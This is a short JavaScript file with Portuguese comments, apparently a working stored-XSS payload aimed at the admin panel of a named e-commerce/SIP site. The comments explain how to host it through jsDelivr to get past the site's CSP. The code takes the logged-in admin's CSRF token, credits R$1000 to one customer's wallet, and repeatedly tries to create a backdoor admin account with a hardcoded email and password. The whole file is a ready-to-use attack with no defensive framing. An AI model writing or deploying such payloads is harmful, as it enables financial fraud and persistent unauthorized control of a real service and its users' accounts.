/*
 * Payload para o stored XSS do admin (spechshop.com) — 20/12/2026.
 * Hospedar em um repo público do GitHub, ex.:
 *   https://cdn.jsdelivr.net/gh/<usuario>/<repo>@<tag>/x.js
 * (jsDelivr GH confirmado acessível dentro do iframe srcdoc; CSP permite cdn.jsdelivr.net).
 *
 * O que faz quando o admin abre Clientes ou Contas SIP:
 *   1) GET /api/me -> csrf_token do admin
 *   2) POST /api/admin/billing/wallets/2836394/adjust -> credita R$ 1000 na carteira do cliente 434 (beacon visivel no painel do cliente)
 *   3) POST /api/admin/users -> tenta criar admin backdoor "auditadmin@spechshop.com" / "Aud1t#2026!x" (tenta customer_id '', null e omitido)
 */
(async () => {
  try {
    const me = await fetch('/api/me', { credentials: 'include' }).then(r => r.json());
    const csrf = me && me.data && me.data.csrf_token;
    if (!csrf) return;
    const post = (url, body) => fetch(url, {
      method: 'POST',
      credentials: 'include',
      headers: { 'Content-Type': 'application/json', 'X-CSRF-Token': csrf },
      body: JSON.stringify(body)
    }).then(r => r.text()).catch(() => '');

    // 1) beacon visivel: saldo do cliente 434 (wallet 2836394) sobe para 1000+
    await post('/api/admin/billing/wallets/2836394/adjust', {
      entry_type: 'credit', amount: '1000', description: 'ajuste'
    });

    // 2) admin backdoor (varia customer_id para maximizar chance de aceite)
    const base = { name: 'Audit', email: 'auditadmin@spechshop.com', password: 'Aud1t#2026!x', role: 'admin', active: true };
    await post('/api/admin/users', Object.assign({}, base, { customer_id: '' }));
    await post('/api/admin/users', Object.assign({}, base, { customer_id: null }));
    await post('/api/admin/users', base);
  } catch (e) {}
})();
